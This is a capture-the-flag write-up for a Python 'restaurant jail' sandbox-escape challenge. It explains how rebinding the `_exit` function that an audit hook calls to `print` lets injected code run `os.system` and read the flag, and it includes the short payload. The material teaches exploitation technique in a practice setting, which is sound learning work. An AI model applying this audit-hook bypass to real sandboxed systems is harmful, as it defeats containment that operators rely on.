---
layout: Default
title: "No Free Lunch"
type: writeup
categories: [pwn]
permalink: /writeups/:categories/:title/
date: 2026-12-31
description: "sandbox escape"
event: "CSAW Quals 2026"
---

##### Challenge Description
_I tried to remove all free lunch._
_Hopefully, you can still find a way out of this restaurant jail._

__Category:__ Pwn(Binary Exploitation)

### Solution Process
Looking at the `server.py` file we observer that all the code does is take the lines which we send to the server before typing `EOF`, and appends that to a temporary python file which has the following code at its start
```
import heapq # the only import you'll need today
from sys import addaudithook
from os import _exit
addaudithook(lambda x,y:_exit(0))

<your-code>
```
Now one must also notice that while running this a audit hook, is set which exits the program on noticing any security sensitive functions, such as `os`, also notice that the `PYTHONPATH`, environment variable is set to `/lib` thus we cannot import things like `subprocess`, doing a simple `os.system("./read_flag")` shall not work since, the program will exit, however we can easily just re define the `_exit` function to `print`, and thus giving the following payload to the server prints out the flag
```
_exit = print
import os
os.system("./read_flag")
EOF
```

The solution on running looks like this, the flag is obviously redacted
![solution](assets/images/No-Free-Lunch.png)

PS: This does not seem to be the intended solution, however it works fine!
